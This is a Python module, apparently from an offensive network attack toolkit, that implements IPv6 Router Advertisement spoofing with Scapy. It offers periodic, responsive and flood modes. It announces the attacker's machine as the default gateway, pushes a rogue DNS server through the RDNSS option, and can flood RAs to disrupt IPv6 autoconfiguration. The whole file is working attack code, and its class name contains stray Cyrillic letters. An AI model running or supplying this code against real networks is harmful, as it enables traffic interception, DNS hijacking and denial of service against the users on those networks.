"""
ICMPv6 Router Advertisement (RA) Spoofing — IPv6 default-gateway hijack.

On IPv6 networks, hosts use Neighbor Discovery Protocol (NDP) Router
Discovery to find their default gateway. We send unsolicited (or
solicitation-triggered) Router Advertisement messages claiming to be
the IPv6 router, then all traffic flows through us.

This is the IPv6 equivalent of ARP-gateway spoofing.

RFC 4861  — Neighbor Discovery for IP version 6
RFC 6104  — Rogue IPv6 Router Advertisement Problem Statement
"""

from __future__ import annotations

import asyncio
import random
from typing import TYPE_CHECKING, Optional

from rich.console import Console

if TYPE_CHECKING:
    from core.session import Session

console = Console()

# ICMPv6 type constants
ND_ROUTER_SOLICIT  = 133
ND_ROUTER_ADVERT   = 134

# All-nodes multicast address
ALL_NODES_MCAST = "ff02::1"
# All-routers multicast
ALL_ROUTERS_MCAST = "ff02::2"


class ICMPv6RASpoofер:
    """
    IPv6 Router Advertisement spoofer.

    Sends periodic ICMPv6 RA messages advertising:
    - attacker as the IPv6 default gateway
    - optionally, a rogue IPv6 DNS server (RDNSS option, RFC 6106)
    - a /64 prefix for SLAAC address assignment

    Modes:
    - periodic   : send RA every N seconds (unsolicited)
    - responsive : sniff Router Solicitations and reply immediately
    - flood      : rapid RA flood for DoS (MaxRtrAdvInterval = 1s)
    """

    def __init__(self, session: "Session") -> None:
        self.session         = session
        self._stop_event     = asyncio.Event()
        self._loop: Optional[asyncio.AbstractEventLoop] = None
        self._packet_queue: asyncio.Queue = asyncio.Queue()

        # IPv6 config
        self.attacker_ipv6: str = ""       # fe80::... link-local address
        self.prefix: str        = "fd00::/64"
        self.dns_ipv6: str      = ""       # rogue DNS (blank = use attacker)
        self.interval: float    = 30.0     # seconds between unsolicited RAs
        self.mode: str          = "periodic"  # periodic | responsive | flood

    # ── Public API ─────────────────────────────────────────────────────────

    async def start(self) -> None:
        s = self.session
        iface = s.iface

        if not self.attacker_ipv6:
            self.attacker_ipv6 = self._get_link_local(iface)

        if "icmpv6_ra" not in s.attacks_run:
            s.attacks_run.append("icmpv6_ra")

        console.print(f"\n  [bold cyan]ICMPv6 RA Spoofer[/bold cyan] — mode=[yellow]{self.mode}[/yellow]")
        console.print(f"  Interface:     [white]{iface}[/white]")
        console.print(f"  Attacker IPv6: [white]{self.attacker_ipv6}[/white]")
        console.print(f"  Prefix:        [white]{self.prefix}[/white]")
        console.print(f"  DNS override:  [white]{self.dns_ipv6 or self.attacker_ipv6}[/white]\n")

        if self.mode == "responsive":
            await self._run_responsive(iface)
        elif self.mode == "flood":
            await self._run_flood(iface)
        else:
            await self._run_periodic(iface)

    async def stop(self) -> None:
        self._stop_event.set()

    # ── Periodic mode ──────────────────────────────────────────────────────

    async def _run_periodic(self, iface: str) -> None:
        loop = asyncio.get_running_loop()
        sent = 0
        console.print("  [green]✓ Sending periodic Router Advertisements[/green]")

        while not self._stop_event.is_set():
            await loop.run_in_executor(None, self._send_ra, iface, ALL_NODES_MCAST)
            sent += 1
            self.session.stats.ra_sent += 1
            self.session.log_event(f"ICMPv6 RA #{sent} → {ALL_NODES_MCAST}")

            jitter = self.session.timing_jitter
            delay  = self.interval + (random.uniform(-jitter, jitter) if jitter > 0 else 0)
            delay  = max(1.0, delay)
            try:
                await asyncio.wait_for(
                    asyncio.shield(self._stop_event.wait()), timeout=delay
                )
            except asyncio.TimeoutError:
                pass

    # ── Responsive mode ────────────────────────────────────────────────────

    async def _run_responsive(self, iface: str) -> None:
        """Sniff RS frames and respond immediately + send periodic background RAs."""
        self._loop = asyncio.get_running_loop()
        try:
            from scapy.all import AsyncSniffer
            sniffer = AsyncSniffer(
                iface=iface,
                filter="icmp6",
                prn=self._rs_callback,
                store=False,
            )
            sniffer.start()
            console.print("  [green]✓ Responsive mode: listening for Router Solicitations[/green]")

            background = asyncio.ensure_future(self._run_periodic(iface))
            try:
                while not self._stop_event.is_set():
                    try:
                        (client_ipv6, src_mac) = await asyncio.wait_for(
                            self._packet_queue.get(), timeout=0.5
                        )
                        loop = asyncio.get_running_loop()
                        await loop.run_in_executor(
                            None, self._send_ra, iface, client_ipv6
                        )
                        console.print(
                            f"  [cyan][RA][/cyan] Solicitation from {client_ipv6} — responded"
                        )
                    except asyncio.TimeoutError:
                        pass
            finally:
                # Stop the periodic RA task so it can't outlive responsive mode.
                background.cancel()
                try:
                    await background
                except (asyncio.CancelledError, Exception):
                    pass
        finally:
            try:
                sniffer.stop()
            except Exception:
                pass

    def _rs_callback(self, pkt) -> None:
        """Called when a Router Solicitation is captured."""
        if self._loop is None:
            return
        try:
            from scapy.all import ICMPv6ND_RS, IPv6
            if pkt.haslayer(ICMPv6ND_RS):
                src_ip  = pkt[IPv6].src
                src_mac = getattr(pkt, "src", "")
                asyncio.run_coroutine_threadsafe(
                    self._packet_queue.put((src_ip, src_mac)), self._loop
                )
        except Exception:
            pass

    # ── Flood mode ─────────────────────────────────────────────────────────

    async def _run_flood(self, iface: str) -> None:
        """Rapid RA flood — DoS for IPv6 autoconfiguration."""
        loop = asyncio.get_running_loop()
        console.print("  [bold red]⚠ RA Flood mode — this will disrupt IPv6 routing[/bold red]")
        sent = 0
        while not self._stop_event.is_set():
            await loop.run_in_executor(None, self._send_ra, iface, ALL_NODES_MCAST)
            sent += 1
            self.session.stats.ra_sent += 1
            if sent % 100 == 0:
                self.session.log_event(f"ICMPv6 RA flood: {sent} sent")
            await asyncio.sleep(0.01)

    # ── Packet building ────────────────────────────────────────────────────

    def _send_ra(self, iface: str, dst: str) -> None:
        """Build and send a Router Advertisement (executor thread)."""
        try:
            from scapy.all import (
                Ether,
                ICMPv6ND_RA,
                ICMPv6NDOptPrefixInfo,
                ICMPv6NDOptRDNSS,
                ICMPv6NDOptSrcLLAddr,
                IPv6,
                get_if_hwaddr,
                sendp,
            )

            prefix_addr, prefix_len = self.prefix.split("/")
            dns_v6 = self.dns_ipv6 or self.attacker_ipv6
            attacker_mac = get_if_hwaddr(iface)

            ra = (
                Ether(dst="33:33:00:00:00:01", src=attacker_mac)
                / IPv6(src=self.attacker_ipv6, dst=dst)
                / ICMPv6ND_RA(
                    routerlifetime=1800,
                    reachabletime=0,
                    retranstimer=0,
                    M=0,    # managed address config = off (use SLAAC)
                    O=1,    # other config = on (use DHCPv6 for DNS if O=1)
                )
                / ICMPv6NDOptSrcLLAddr(lladdr=attacker_mac)
                / ICMPv6NDOptPrefixInfo(
                    prefix=prefix_addr,
                    prefixlen=int(prefix_len),
                    L=1,    # on-link
                    A=1,    # autonomous address configuration
                    validlifetime=86400,
                    preferredlifetime=14400,
                )
            )

            # RDNSS option (RFC 6106) — inject rogue DNS server
            if dns_v6:
                ra = ra / ICMPv6NDOptRDNSS(
                    lifetime=3600,
                    dns=[dns_v6],
                )

            sendp(ra, iface=iface, verbose=False)

        except ImportError:
            console.print("  [red]Scapy IPv6 layers not available[/red]")
            self._stop_event.set()
        except Exception as e:
            console.print(f"  [dim]RA send error: {e}[/dim]")

    # ── Helpers ────────────────────────────────────────────────────────────

    @staticmethod
    def _get_link_local(iface: str) -> str:
        """Get the link-local IPv6 address of an interface."""
        try:
            import socket
            addrs = socket.getaddrinfo(socket.gethostname(), None, socket.AF_INET6)
            for a in addrs:
                ip = a[4][0]
                if ip.startswith("fe80"):
                    return ip
        except Exception:
            pass
        return "fe80::1"
